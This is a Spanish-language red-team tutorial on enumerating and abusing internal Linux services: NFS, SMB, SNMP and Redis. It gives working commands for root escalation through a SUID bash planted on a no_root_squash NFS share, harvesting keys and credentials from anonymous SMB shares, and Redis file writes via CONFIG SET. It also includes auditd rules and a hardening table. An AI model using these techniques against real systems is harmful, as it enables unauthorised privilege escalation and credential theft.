---
title: "Enumeración y Abuso de Servicios Internos en Linux: NFS, SMB, SNMP y Redis"
categories: [Ciberseguridad, Red Team]
tags: [Linux, Red Team, Enumeracion, NFS, SMB, SNMP, Redis, OpSec]
date: 2027-01-08
published: true
page_id: 45
---

{% assign _026_enum_ofensiva = site.posts | where: "page_id", 26 | first %}
{% assign _028_escalada_priv = site.posts | where: "page_id", 28 | first %}
{% assign _031_evasion_deteccion_opsec = site.posts | where: "page_id", 31 | first %}
{% assign _036_nmap_avanzado = site.posts | where: "page_id", 36 | first %}

Al conseguir acceso a un primer host Linux dentro de una red corporativa, los servicios internos suelen tener **mucho menos endurecimiento que el perímetro externo**. Sin embargo, lanzar escáneres agresivos desde dentro dispara alertas de inmediato en sistemas de detección y puede saturar servicios legados.

Este manual de campo cubre cuatro servicios clásicos —**NFS**, **SMB**, **SNMP** y **Redis**— priorizando verificación manual de bajo ruido, comprensión real de sus fallos de configuración, su impacto directo en escalada y movimiento lateral, y cómo endurecerlos y monitorearlos correctamente.

> **Aviso de laboratorio:** Todas las pruebas y comandos de este artículo deben ejecutarse únicamente en entornos propios, laboratorios controlados o sistemas con autorización explícita por escrito.

### 📋 Ficha Técnica

| Atributo | Detalle |
| :--- | :--- |
| **Entorno** | Redes internas GNU/Linux |
| **Herramientas** | `showmount`, `mount`, `smbclient`, `snmpwalk`, `redis-cli`, `nc`, `ss` |
| **Enfoque** | Enumeración manual de bajo ruido, `no_root_squash`, *null sessions*, OIDs críticos de SNMP y *local trust* en Redis |
| **Relación** | Complementa Enumeración (`#026`), Escalada (`#028`), OpSec (`#031`) y Nmap Avanzado (`#036`) |

## Índice

* [1. NFS (`2049/tcp`): `no_root_squash`, `anonuid` y escalada vía SUID](#nfs)
* [2. SMB (`445/tcp`): recursos compartidos, `smb.conf` y *null sessions*](#smb)
* [3. SNMP (`161/udp`): enumeración silenciosa de procesos, rutas e interfaces](#snmp)
* [4. Redis (`6379/tcp` o Unix socket): confianza sin autenticación y abuso de `CONFIG`](#redis)
* [5. Detección (`auditd` / red) y matriz rápida de verificación y *hardening*](#resumen-servicios)

<br>

---

<div id="nfs"></div>

## 1. NFS (`2049/tcp`): `no_root_squash`, `anonuid` y escalada vía SUID

**Network File System (NFS)** expone directorios compartidos (`/home`, `/backup`, `/srv`) cuyas reglas residen en `/etc/exports`. El fallo más grave es **`no_root_squash`**, que permite que un cliente que monta el recurso como `root` conserve privilegios de `root` real sobre los archivos del servidor.

```bash
# Listar recursos exportados (si estás en el propio host, lee /etc/exports directamente)
❯ cat /etc/exports 2>/dev/null
❯ showmount -e 10.10.10.20

# Montar el recurso en tu máquina o entorno de laboratorio donde eres root
❯ mkdir -p /mnt/nfs_share
❯ mount -t nfs 10.10.10.20:/srv/share /mnt/nfs_share -o nolock
```

### Qué mirar además de `no_root_squash`

* **`root_squash`:** es el valor seguro por defecto; traduce el `uid=0` del cliente a `nobody` (`nfsnobody`).
* **`all_squash` con `anonuid`/`anongid`:** fuerza a todos los usuarios a un UID concreto. Si ese UID pertenece a un usuario de servicio con privilegios (por ejemplo `www-data` o un administrador), el acceso al *share* hereda sus permisos.
* **`insecure`:** permite conexiones desde puertos origen mayores a 1024 (útil cuando se monta a través de túneles o clientes no privilegiados).

Si `/srv/share` está exportado con `no_root_squash` y se monta en el objetivo sin la opción `nosuid`, copiar un binario con bit **SUID** desde un cliente `root` (ver <a href="{{ _028_escalada_priv.url }}">Escalada de Privilegios en Linux</a>) otorga ejecución privilegiada al volver al servidor destino:

```bash
# En el cliente (como root) sobre el recurso montado:
❯ cp /bin/bash /mnt/nfs_share/rootbash
❯ chmod +s /mnt/nfs_share/rootbash

# En el servidor objetivo (como usuario sin privilegios):
❯ /srv/share/rootbash -p
```

*(Alternativa silenciosa: si tienes escritura en un `/home/<usuario>/.ssh` exportado por NFS, añadir una llave pública en `authorized_keys` evita dejar binarios SUID en disco).*

<br>

---

<div id="smb"></div>

## 2. SMB (`445/tcp`): recursos compartidos, `smb.conf` y *null sessions*

Incluso en redes mayoritariamente Linux, **Samba** se usa con frecuencia para compartir respaldos, scripts o configuraciones con equipos Windows. Antes de probar fuerza bruta, verifica siempre acceso anónimo o de invitado:

```bash
# Listar recursos compartidos sin contraseña (null session)
❯ smbclient -L //10.10.10.20 -N

# Conectarse a un recurso accesible y listar contenido
❯ smbclient //10.10.10.20/backups -N -c "ls"

# Si estás dentro del host, auditar la configuración local de Samba
❯ testparm -s 2>/dev/null | grep -E '\[|path|guest ok|writable|force user|map to guest'
```

### Qué buscar en `smb.conf` y dentro de los *shares*

* **`guest ok = yes` + `writable = yes`:** permite subir o modificar archivos sin autenticarse.
* **`force user = root`:** cualquier operación sobre ese *share* se ejecuta con identidad de `root`.
* **Artefactos de alto valor:** archivos `.env`, llaves SSH (`id_rsa`), respaldos `.tar.gz`, *scripts* de despliegue, archivos `*.conf` y credenciales reutilizadas en otros servicios internos.

<br>

---

<div id="snmp"></div>

## 3. SNMP (`161/udp`): enumeración silenciosa de procesos, rutas e interfaces

Muchos administradores habilitan **SNMP v1/v2c** con *community strings* por defecto (`public`, `private`) para herramientas de monitoreo. Como corre sobre UDP, suele pasar desapercibido en escaneos TCP rápidos (ver <a href="{{ _036_nmap_avanzado.url }}">Nmap Avanzado</a>).

```bash
# Consultar procesos en ejecución (OID hrSWRunPath y hrSWRunParameters)
❯ snmpwalk -v2c -c public 10.10.10.20 1.3.6.1.2.1.25.4.2.1.4
❯ snmpwalk -v2c -c public 10.10.10.20 1.3.6.1.2.1.25.4.2.1.5

# Consultar descripción del sistema (versión de kernel y SO)
❯ snmpwalk -v2c -c public 10.10.10.20 1.3.6.1.2.1.1.1

# Consultar direcciones IP y rutas de red conocidas por el host
❯ snmpwalk -v2c -c public 10.10.10.20 1.3.6.1.2.1.4.20.1.1
```

En auditorías reales, la tabla de parámetros de procesos (`hrSWRunParameters`) puede exponer **argumentos sensibles pasados por línea de comandos**, rutas de *scripts* internos y datos de servicio sin necesidad de autenticarse en el servidor. Además, las tablas de red ayudan a descubrir **subredes internas adicionales** antes de hacer *pivoting*. El contenido exacto depende de las OIDs expuestos y de los permisos de la comunidad SNMP.

<br>

---

<div id="redis"></div>

## 4. Redis (`6379/tcp` o Unix socket): confianza sin autenticación y abuso de `CONFIG`

Redis está diseñado para redes confiables y con frecuencia se despliega en `127.0.0.1`, en un **socket Unix** o en la red interna **sin `requirepass`**. Cuando es accesible, permite leer datos de sesión, caché sensible o —en configuraciones descuidadas— escribir archivos arbitrarios en disco con `CONFIG SET dir` y `SAVE`.

```bash
# Verificar acceso y versión sin autenticación
❯ redis-cli -h 10.10.10.20 INFO server

# Alternativa si no existe redis-cli (usando netcat o bash /dev/tcp)
❯ printf "PING\r\nINFO keyspace\r\nQUIT\r\n" | nc -nv 10.10.10.20 6379

# Listar claves de forma segura en producción usando SCAN (nunca KEYS *)
❯ redis-cli -h 10.10.10.20 SCAN 0 COUNT 20
```

### Impacto crítico: escritura de archivos con `CONFIG SET`

Si Redis corre bajo una cuenta con permisos de escritura sobre una ruta concreta, los comandos `CONFIG SET dir <ruta>`, `CONFIG SET dbfilename <archivo>` y `SAVE` pueden permitir escribir archivos en esa ruta. Por ejemplo, en un laboratorio autorizado se puede probar si una configuración controla el destino de escritura; el impacto real depende de la identidad del proceso, los permisos del sistema de archivos y las versiones o políticas que restringen `CONFIG`.

```bash
# Solo verificación en entorno de laboratorio: comprobar si el comando CONFIG está habilitado
❯ redis-cli -h 10.10.10.20 CONFIG GET dir
❯ redis-cli -h 10.10.10.20 CONFIG GET dbfilename
```

<br>

---

<div id="resumen-servicios"></div>

## 5. Detección (`auditd` / red) y matriz rápida de verificación y *hardening*

Como analizamos en <a href="{{ _031_evasion_deteccion_opsec.url }}">Evasión de Detección y OpSec en Linux</a>, monitorear los archivos de configuración y el acceso lateral a estos puertos puede ayudar a detectar abuso con una línea base adecuada:

```bash
# Reglas auditd para vigilar cambios en exportaciones NFS y configuración de Samba/SNMP/Redis
-w /etc/exports -p wa -k nfs_exports_change
-w /etc/samba/smb.conf -p wa -k smb_config_change
-w /etc/snmp/snmpd.conf -p wa -k snmp_config_change
-w /etc/redis/redis.conf -p wa -k redis_config_change
```

| Servicio | Verificación mínima | Riesgo crítico | *Hardening* principal |
| :--- | :--- | :--- | :--- |
| **NFS** (`2049/tcp`) | `showmount -e <ip>` / `cat /etc/exports` | `no_root_squash` + montaje sin `nosuid` | Usar `root_squash`, `nosuid`, `nodev` y limitar por subred. |
| **SMB** (`445/tcp`) | `smbclient -L //<ip> -N` / `testparm -s` | Exposición anónima de respaldos o `force user = root` | Deshabilitar `map to guest`, exigir SMBv3 y ACLs estrictas. |
| **SNMP** (`161/udp`) | `snmpwalk -v2c -c public <ip>` | Fuga de procesos, rutas y credenciales en `OID` | Migrar a **SNMPv3** con autenticación/cifrado y restringir IPs. |
| **Redis** (`6379/tcp`) | `redis-cli -h <ip> PING` | Acceso sin clave y escritura arbitraria (`CONFIG SET`) | Bind solo en `127.0.0.1`, `requirepass` / ACLs y renombrar/deshabilitar `CONFIG`. |

# Cierre

Como recordamos en <a href="{{ _026_enum_ofensiva.url }}">Enumeración Ofensiva y Reconocimiento de Bajo Ruido</a>, una sola consulta puntual a estos servicios suele entregar más contexto real que un escaneo ruidoso de miles de puertos.
